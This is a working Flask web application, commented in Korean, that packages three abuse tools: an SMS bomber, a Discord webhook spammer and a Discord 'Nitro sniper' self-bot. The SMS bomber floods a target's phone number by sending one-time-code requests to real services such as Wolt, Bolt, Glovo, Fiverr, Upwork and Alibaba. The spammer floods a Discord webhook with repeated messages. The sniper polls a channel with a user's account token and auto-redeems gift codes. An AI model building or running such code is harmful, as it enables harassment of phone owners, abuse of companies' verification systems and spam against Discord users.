from flask import Flask, request, jsonify, render_template_string
import asyncio
import aiohttp
import random
import re
import os

app = Flask(__name__)

RUNNING_STATE = {"sms": False, "webhook": False, "nitro": False}

HTML = """
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Ultimate Toolkit 6767</title>
<style>
    body { background-color: #111; color: #fff; font-family: system-ui, sans-serif; margin: 0; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
    .container { width: 100%; max-width: 440px; padding: 20px; box-sizing: border-box; }
    h1 { font-size: 24px; text-align: center; margin-bottom: 20px; color: #ff2d2d; }
    .tabs { display: flex; margin-bottom: 20px; border-bottom: 1px solid #333; }
    .tab { flex: 1; text-align: center; padding: 10px; cursor: pointer; color: #888; font-weight: bold; }
    .tab.active { color: #ff2d2d; border-bottom: 2px solid #ff2d2d; }
    .tab-content { display: none; }
    .tab-content.active { display: block; }
    .input-group { margin-bottom: 15px; }
    label { display: block; margin-bottom: 5px; font-size: 14px; color: #aaa; }
    input { width: 100%; padding: 12px; background-color: #222; border: 1px solid #333; border-radius: 6px; color: #fff; font-size: 16px; box-sizing: border-box; outline: none; }
    input:focus { border-color: #ff2d2d; }
    .btn-group { display: flex; gap: 10px; }
    .btn { flex: 1; padding: 14px; background-color: #ff2d2d; color: #fff; border: none; border-radius: 6px; font-size: 16px; font-weight: bold; cursor: pointer; transition: 0.3s; }
    .btn:hover { background-color: #e60000; box-shadow: 0 0 15px rgba(255, 45, 45, 0.6); }
    .btn:active { background-color: #cc0000; }
    .btn:disabled { background-color: #555; cursor: not-allowed; }
    .btn-stop { background-color: #333; border: 1px solid #ff2d2d; color: #ff2d2d; display: none; }
    .btn-stop:hover { background-color: #ff2d2d; color: #fff; }
    .terminal { margin-top: 20px; background-color: #000; border: 1px solid #333; border-radius: 6px; padding: 10px; height: 200px; overflow-y: auto; font-family: monospace; font-size: 12px; color: #0f0; white-space: pre-wrap; }
</style>
</head>
<body>
    <div class="container">
        <h1>Ultimate Toolkit 6767</h1>
        <div class="tabs">
            <div class="tab active" onclick="switchTab('sms')">SMS Bomb</div>
            <div class="tab" onclick="switchTab('webhook')">Webhook</div>
            <div class="tab" onclick="switchTab('nitro')">Nitro Sniper</div>
        </div>

        <div id="sms" class="tab-content active">
            <div class="input-group"><label>Target Phone</label><input type="text" id="phone" placeholder="01012345678"></div>
            <div class="input-group"><label>Request Count</label><input type="number" id="sms_count" value="30"></div>
            <div class="btn-group">
                <button class="btn" id="sms-btn" onclick="runTool('sms', '/api/sms', {phone: document.getElementById('phone').value, count: document.getElementById('sms_count').value})">Execute</button>
                <button class="btn btn-stop" id="sms-stop" onclick="stopTool('sms')">STOP</button>
            </div>
        </div>

        <div id="webhook" class="tab-content">
            <div class="input-group"><label>Webhook URL</label><input type="text" id="webhook_url" placeholder="https://discord.com/api/webhooks/..."></div>
            <div class="input-group"><label>Message</label><input type="text" id="webhook_msg" value="6767"></div>
            <div class="input-group"><label>Request Count</label><input type="number" id="webhook_count" value="50"></div>
            <div class="btn-group">
                <button class="btn" id="webhook-btn" onclick="runTool('webhook', '/api/webhook', {url: document.getElementById('webhook_url').value, msg: document.getElementById('webhook_msg').value, count: document.getElementById('webhook_count').value})">Execute</button>
                <button class="btn btn-stop" id="webhook-stop" onclick="stopTool('webhook')">STOP</button>
            </div>
        </div>

        <div id="nitro" class="tab-content">
            <div class="input-group"><label>Your Discord Token</label><input type="text" id="nitro_token" placeholder="MTE..."></div>
            <div class="input-group"><label>Channel ID to Snipe</label><input type="text" id="nitro_channel" placeholder="1234567890"></div>
            <div class="btn-group">
                <button class="btn" id="nitro-btn" onclick="runTool('nitro', '/api/nitro', {token: document.getElementById('nitro_token').value, channel: document.getElementById('nitro_channel').value})">Start</button>
                <button class="btn btn-stop" id="nitro-stop" onclick="stopTool('nitro')">STOP</button>
            </div>
        </div>

        <div class="terminal" id="log">Ready...</div>
    </div>

    <script>
        function switchTab(tabId) {
            document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
            document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
            event.target.classList.add('active');
            document.getElementById(tabId).classList.add('active');
            document.getElementById('log').innerText = 'Ready...';
        }
        async function runTool(tool, endpoint, data) {
            const logBox = document.getElementById('log');
            const runBtn = document.getElementById(tool + '-btn');
            const stopBtn = document.getElementById(tool + '-stop');
            logBox.innerText = 'Starting...';
            runBtn.disabled = true; runBtn.innerText = "Running...";
            stopBtn.style.display = 'block';
            try {
                const res = await fetch(endpoint, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(data) });
                const result = await res.json();
                if (res.ok) { logBox.innerText = result.log; } else { logBox.innerText = `[-] Error: ${result.error}`; }
            } catch (err) { logBox.innerText = `[-] Network Error: ${err.message}`; }
            finally { 
                runBtn.disabled = false; runBtn.innerText = "Execute"; 
                stopBtn.style.display = 'none';
            }
        }
        async function stopTool(tool) {
            document.getElementById('log').innerText += "\\n[!] 중지 요청 보냄...";
            await fetch('/api/stop/' + tool, { method: 'POST' });
        }
    </script>
</body>
</html>
"""

# 글로벌 서비스 위주 (전 세계 번호 지원하는 놈들)
ENDPOINTS = [
    {"name": "Wolt", "url": "https://consumer-api.wolt.com/v1/pages/otp", "method": "POST", "payload": lambda p: {"phone": p}},
    {"name": "Bolt", "url": "https://api.bolt.eu/auth/otp/request", "method": "POST", "payload": lambda p: {"phone": p}},
    {"name": "Glovo", "url": "https://api.glovoapp.com/v3/auth/otp", "method": "POST", "payload": lambda p: {"phoneNumber": p}},
    {"name": "Fiverr", "url": "https://www.fiverr.com/api/v1/auth/send_otp", "method": "POST", "payload": lambda p: {"phone": p}},
    {"name": "Upwork", "url": "https://www.upwork.com/api/auth/send-otp", "method": "POST", "payload": lambda p: {"phone": p}},
    {"name": "Alibaba", "url": "https://passport.alibaba.com/ac/otp/send.do", "method": "POST", "payload": lambda p: {"phone": p, "countryCode": "82"}},
    {"name": "HttpBin", "url": "https://httpbin.org/post", "method": "POST", "payload": lambda p: {"phone": p}}
]

async def run_sms(phone, count):
    logs = []
    RUNNING_STATE["sms"] = True
    sem = asyncio.Semaphore(10)
    
    async def send_one(session, i, ep):
        if not RUNNING_STATE["sms"]: return
        async with sem:
            if not RUNNING_STATE["sms"]: return
            try:
                headers = {
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                    "Accept": "application/json, text/plain, */*",
                    "Content-Type": "application/json"
                }
                if "headers" in ep: headers.update(ep["headers"])

                # 🔥 국가코드 +82 강제로 붙이기 (한국 번호 인식하게)
                # 예: 01012345678 -> +821012345678
                clean_phone = "+82" + phone[1:] if phone.startswith("0") else phone

                if ep.get("method") == "GET":
                    async with session.get(ep["url"], params=ep["payload"](clean_phone), headers=headers, timeout=5) as r:
                        status = r.status
                        text = await r.text()
                else:
                    async with session.post(ep["url"], json=ep["payload"](clean_phone), headers=headers, timeout=5) as r:
                        status = r.status
                        text = await r.text()

                if status in (200, 201, 202):
                    if any(err in text.lower() for err in ["error", "invalid", "fail", "not found", "false"]):
                        logs.append(f"[-] {i+1} [{ep['name']}] Fake OK (내용: {text[:20]}...)")
                    else:
                        logs.append(f"[+] {i+1}/{count} [{ep['name']}] 진짜 성공! (문자 확인해)")
                else:
                    logs.append(f"[-] {i+1} [{ep['name']}] Failed: {status}")
            except Exception as e:
                logs.append(f"[!] {i+1} [{ep['name']}] Error: {type(e).__name__}")
            await asyncio.sleep(random.uniform(0.1, 0.3))
            
    async with aiohttp.ClientSession() as session:
        tasks = [send_one(session, i, random.choice(ENDPOINTS)) for i in range(int(count))]
        await asyncio.gather(*tasks)
        
    if not RUNNING_STATE["sms"]: logs.append("\\n[-] 작업이 사용자에 의해 중지되었습니다.")
    RUNNING_STATE["sms"] = False
    return "\\n".join(logs)

async def run_webhook(url, msg, count):
    logs = []
    RUNNING_STATE["webhook"] = True
    sem = asyncio.Semaphore(5)
    
    async def send_one(session, i):
        if not RUNNING_STATE["webhook"]: return
        async with sem:
            if not RUNNING_STATE["webhook"]: return
            try:
                async with session.post(url, json={"content": msg}, timeout=5) as r:
                    if r.status in (200, 204): logs.append(f"[+] {i+1}/{count} OK")
                    elif r.status == 429:
                        data = await r.json()
                        wait = data.get("retry_after", 1.0)
                        logs.append(f"[!] {i+1} Rate limited. Wait {wait}s")
                        await asyncio.sleep(wait)
                    else: logs.append(f"[-] {i+1} Failed: HTTP {r.status}")
            except Exception as e: logs.append(f"[-] {i+1} Error: {type(e).__name__}")
            await asyncio.sleep(random.uniform(0.1, 0.4))
            
    async with aiohttp.ClientSession() as session:
        tasks = [send_one(session, i) for i in range(int(count))]
        await asyncio.gather(*tasks)
        
    if not RUNNING_STATE["webhook"]: logs.append("\\n[-] 작업이 사용자에 의해 중지되었습니다.")
    RUNNING_STATE["webhook"] = False
    return "\\n".join(logs)

async def run_nitro(token, channel_id):
    logs = []
    RUNNING_STATE["nitro"] = True
    headers = {"Authorization": token, "User-Agent": "Mozilla/5.0"}
    url = f"https://discord.com/api/v9/channels/{channel_id}/messages?limit=10"
    
    async with aiohttp.ClientSession() as session:
        logs.append(f"[*] Polling channel {channel_id} for Nitro...")
        seen = set()
        for _ in range(50):
            if not RUNNING_STATE["nitro"]: break
            try:
                async with session.get(url, headers=headers, timeout=5) as r:
                    if r.status == 200:
                        msgs = await r.json()
                        for m in msgs:
                            if m['id'] not in seen:
                                seen.add(m['id'])
                                match = re.search(r"(?:discord\\.gift/|discord\\.com/gifts/|discordapp\\.com/gifts/)([A-Za-z0-9_-]{16,24})", m.get('content', ''))
                                if match:
                                    code = match.group(1)
                                    logs.append(f"[!] Found gift code: {code}")
                                    claim_url = f"https://discord.com/api/v9/entitlements/gift-codes/{code}/redeem"
                                    async with session.post(claim_url, headers=headers, json={}) as cr:
                                        if cr.status == 200: logs.append(f"[+] CLAIMED {code}!")
                                        else: logs.append(f"[-] Failed to claim {code}: {cr.status}")
            except Exception as e: logs.append(f"[!] Error: {e}")
            await asyncio.sleep(2)
            
    if not RUNNING_STATE["nitro"]: logs.append("\\n[-] 작업이 사용자에 의해 중지되었습니다.")
    RUNNING_STATE["nitro"] = False
    return "\\n".join(logs)

@app.route('/')
def index(): return render_template_string(HTML)
@app.route('/api/sms', methods=['POST'])
def api_sms():
    data = request.json
    return jsonify({"log": asyncio.run(run_sms(data['phone'], data['count']))})
@app.route('/api/webhook', methods=['POST'])
def api_webhook():
    data = request.json
    return jsonify({"log": asyncio.run(run_webhook(data['url'], data['msg'], data['count']))})
@app.route('/api/nitro', methods=['POST'])
def api_nitro():
    data = request.json
    return jsonify({"log": asyncio.run(run_nitro(data['token'], data['channel']))})
@app.route('/api/stop/<tool>', methods=['POST'])
def api_stop(tool):
    if tool in RUNNING_STATE:
        RUNNING_STATE[tool] = False
        return jsonify({"status": "stopping"})
    return jsonify({"error": "invalid tool"}), 400

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
